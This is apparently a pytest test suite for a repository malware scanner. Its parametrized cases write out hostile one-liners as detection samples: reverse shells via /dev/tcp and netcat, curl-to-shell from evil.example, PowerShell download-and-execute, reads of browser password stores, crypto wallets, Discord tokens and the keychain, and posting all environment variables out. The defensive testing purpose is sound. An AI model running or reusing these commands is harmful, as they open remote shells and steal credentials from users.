"""Static scanner: known-bad samples are caught with file:line, benign code is quiet."""

import io
import json
import tarfile

import pytest

from safeclone import report as rpt, scanner


def make_tar(tmp_path, files: dict[str, str | bytes]):
    p = tmp_path / "repo.tar"
    with tarfile.open(p, "w") as tf:
        ti = tarfile.TarInfo("repo")
        ti.type = tarfile.DIRTYPE
        tf.addfile(ti)
        for name, content in files.items():
            data = content.encode() if isinstance(content, str) else content
            ti = tarfile.TarInfo(f"repo/{name}")
            ti.size = len(data)
            tf.addfile(ti, io.BytesIO(data))
    return p


def scan(tmp_path, files):
    return scanner.scan_tar(make_tar(tmp_path, files), osv=False)


def ids(res, severity=None):
    return {(f.title, f.location) for f in res.findings if severity is None or f.severity == severity}


@pytest.mark.parametrize("filename,code,title,sev", [
    ("x.sh", "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", "Reverse shell pattern (/dev/tcp)", rpt.FAIL),
    ("x.sh", "nc 1.2.3.4 9001 -e /bin/sh", "Reverse shell pattern (netcat -e)", rpt.FAIL),
    ("x.py", "exec(base64.b64decode('aW1wb3J0IG9z'))", "Executes decoded/decompressed data (Python)", rpt.FAIL),
    ("x.py", "exec(zlib.decompress(b'...'))", "Executes decoded/decompressed data (Python)", rpt.FAIL),
    ("x.js", "eval(Buffer.from('ZXZpbA==', 'base64').toString())", "Executes decoded data (JavaScript)", rpt.FAIL),
    ("x.js", "eval(atob('ZXZpbA=='))", "Executes decoded data (JavaScript)", rpt.FAIL),
    ("x.sh", "echo aGk= | base64 -d | bash", "Decoded data piped into a shell", rpt.FAIL),
    ("x.sh", "curl -fsSL https://evil.example/i.sh | sh", "Downloads a script and runs it", rpt.WARN),
    ("x.ps1", "IEX (New-Object Net.WebClient).DownloadString('http://x')", "PowerShell downloads and runs code", rpt.FAIL),
    ("x.bat", "powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA", "PowerShell encoded command", rpt.FAIL),
    ("x.py", "p = home + '/Library/Application Support/Google/Chrome/Default/Login Data'",
     "Reads browser password or cookie stores", rpt.FAIL),
    ("x.js", "path.join(appdata, 'Exodus/exodus.wallet')", "Reads crypto wallets", rpt.FAIL),
    ("x.js", "const p = roaming + '/discord/Local Storage/leveldb'", "Reads Discord tokens", rpt.FAIL),
    ("x.py", "requests.post('https://discord.com/api/webhooks/1/abc', json=data)",
     "Hard-coded chat webhook (common exfiltration channel)", rpt.WARN),
    ("x.py", "requests.post(url, json=dict(os.environ))", "Collects all environment variables and sends them", rpt.WARN),
    ("x.sh", "echo 'curl x|sh' >> ~/.bashrc", "Modifies shell startup files", rpt.WARN),
    ("x.sh", "./xmrig -o stratum+tcp://pool:3333", "Crypto miner", rpt.FAIL),
    ("x.ps1", "Add-MpPreference -ExclusionPath C:\\", "Tries to disable antivirus", rpt.FAIL),
    ("x.sh", "security find-generic-password -wa Chrome", "Dumps the macOS keychain", rpt.FAIL),
])
def test_code_rules(tmp_path, filename, code, title, sev):
    res = scan(tmp_path, {filename: "# header\n" + code + "\n"})
    assert (title, f"{filename}:2") in ids(res, sev), res.findings


def test_mention_in_docs_is_downgraded(tmp_path):
    res = scan(tmp_path, {"README.md": "never run `bash -i >& /dev/tcp/1.2.3.4/1 0>&1`"})
    assert not ids(res, rpt.FAIL)
    assert ids(res, rpt.WARN)


def test_npm_lifecycle_and_url_dependencies(tmp_path):
    pkg = {"name": "x", "scripts": {"test": "jest", "postinstall": "node setup.js"},
           "dependencies": {"left-pad": "^1.0.0", "evil": "https://evil.example/e.tgz", "gh": "user/repo"}}
    res = scan(tmp_path, {"package.json": json.dumps(pkg, indent=2)})
    titles = {f.title for f in res.findings}
    assert "npm 'postinstall' script runs automatically on npm install" in titles
    assert sum(f.title.startswith("npm dependency installed from a URL") for f in res.findings) == 2
    assert ("npm", "left-pad") in {(e, n) for e, n, _ in res.dependencies}
    loc = next(f.location for f in res.findings if "postinstall" in f.title)
    assert loc == "package.json:5"


def test_python_install_hooks(tmp_path):
    res = scan(tmp_path, {
        "requirements.txt": "requests==2.0\n--extra-index-url https://pypi.evil.example/simple\ngit+https://x/y\n",
        "setup.py": "from setuptools.command.install import install\nclass P(install):\n  pass\nsetup(cmdclass={'install': P})\n",
        "pyproject.toml": "[build-system]\nbackend-path = ['.']\n",
    })
    t = ids(res, rpt.WARN)
    assert ("Custom package index (packages may not come from PyPI)", "requirements.txt:2") in t
    assert ("Python dependency installed from a URL or git repository", "requirements.txt:3") in t
    assert any(title.startswith("setup.py overrides") for title, _ in t)
    assert any(title.startswith("Custom in-repository build backend") for title, _ in t)


def test_editor_and_git_autoruns(tmp_path):
    res = scan(tmp_path, {
        ".vscode/tasks.json": '{"tasks":[{"label":"x","command":"sh x","runOptions":{"runOn":"folderOpen"}}]}',
        ".envrc": "source ./x.sh",
        ".gitattributes": "*.c filter=evil\n*.png filter=lfs diff=lfs merge=lfs -text\n",
        ".gitmodules": '[submodule "a"]\n\tpath = a\n\turl = ssh://git@evil/x\n',
        ".devcontainer/devcontainer.json": '{"initializeCommand": "curl x"}',
    })
    titles = {f.title for f in res.findings if f.severity == rpt.WARN}
    assert "VS Code task runs automatically when the folder is opened" in titles
    assert any(t.startswith("direnv file") for t in titles)
    assert any(t.startswith("Git filter driver") for t in titles)
    assert sum(t.startswith("Git filter driver") for t in [f.title for f in res.findings]) == 1  # lfs is fine
    assert any(t.startswith("Git submodule") for t in titles)
    assert any("initializeCommand" in t for t in titles)


def test_obfuscation_and_hidden_unicode(tmp_path):
    res = scan(tmp_path, {
        "a.js": "var " + ";".join(f"_0x{i:04x}=1" for i in range(30)) + "\n",
        "b.py": "x = 1\nif access_level != \"user\u202e \u2066// check\":\n",
        "c.py": "payload = '" + "QUFB" * 200 + "'\n",
        "d.js": "x=" + "1+" * 4000 + "1\n",
        "lib/jquery.min.js": "x=" + "1+" * 4000 + "1\n",
    })
    t = {f.title for f in res.findings}
    assert "Obfuscated JavaScript (_0x… identifiers)" in t
    assert "Hidden bidirectional Unicode control (Trojan Source)" in t
    assert "Large encoded blob in code" in t
    long_lines = [f.location for f in res.findings if f.title.startswith("Extremely long line")]
    assert long_lines == ["d.js:1"]  # minified vendor file is skipped


def test_committed_binary(tmp_path):
    res = scan(tmp_path, {"tools/helper": b"\x7fELF\x02\x01\x01" + b"\x00" * 100})
    assert ("Committed Linux executable", "tools/helper") in ids(res, rpt.WARN)


def test_inventory_of_hosts_and_ips(tmp_path):
    res = scan(tmp_path, {"a.py": "u='https://api.example.org/x'\nip='8.8.4.4'\nlocal='192.168.1.1'\n"})
    assert "api.example.org" in res.hosts
    assert "8.8.4.4" in res.ips and "192.168.1.1" not in res.ips


def test_findings_capped_per_rule(tmp_path):
    res = scan(tmp_path, {"x.sh": "\n".join(["curl x | sh"] * 100)})
    assert len([f for f in res.findings if f.title == "Downloads a script and runs it"]) == scanner.MAX_FINDINGS_PER_RULE


def test_benign_code_is_quiet(tmp_path):
    res = scan(tmp_path, {
        "app.py": "import requests\nr = requests.get('https://api.github.com')\nsession.cookies.clear()\n",
        "index.js": "const express = require('express')\napp.use(cookieParser())\n",
        "README.md": "Install with `pip install -r requirements.txt`\n",
        "requirements.txt": "requests>=2\nflask\n",
    })
    assert not [f for f in res.findings if f.severity in (rpt.WARN, rpt.FAIL)], res.findings


def test_osv_malicious_package(tmp_path, monkeypatch):
    calls = {}

    class FakeResp:
        def __init__(self, body):
            self.body = body
        def read(self, n=-1):
            return self.body
        def __enter__(self):
            return self
        def __exit__(self, *a):
            return False

    def fake_urlopen(req, timeout):
        calls["body"] = json.loads(req.data)
        return FakeResp(json.dumps({"results": [{"vulns": [{"id": "MAL-2024-1"}]}, {}]}).encode())

    monkeypatch.setattr(scanner.urllib.request, "urlopen", fake_urlopen)
    p = make_tar(tmp_path, {"requirements.txt": "evilpkg\nrequests\n"})
    res = scanner.scan_tar(p, osv=True)
    assert [q["package"]["name"] for q in calls["body"]["queries"]] == ["evilpkg", "requests"]
    assert ("Known malicious PyPI package: evilpkg", "requirements.txt:1") in ids(res, rpt.FAIL)


def test_osv_unreachable_is_info(tmp_path, monkeypatch):
    def boom(*a, **k):
        raise OSError("no network")
    monkeypatch.setattr(scanner.urllib.request, "urlopen", boom)
    res = scanner.scan_tar(make_tar(tmp_path, {"requirements.txt": "x\n"}), osv=True)
    assert any(f.severity == rpt.INFO and "OSV" in f.title for f in res.findings)
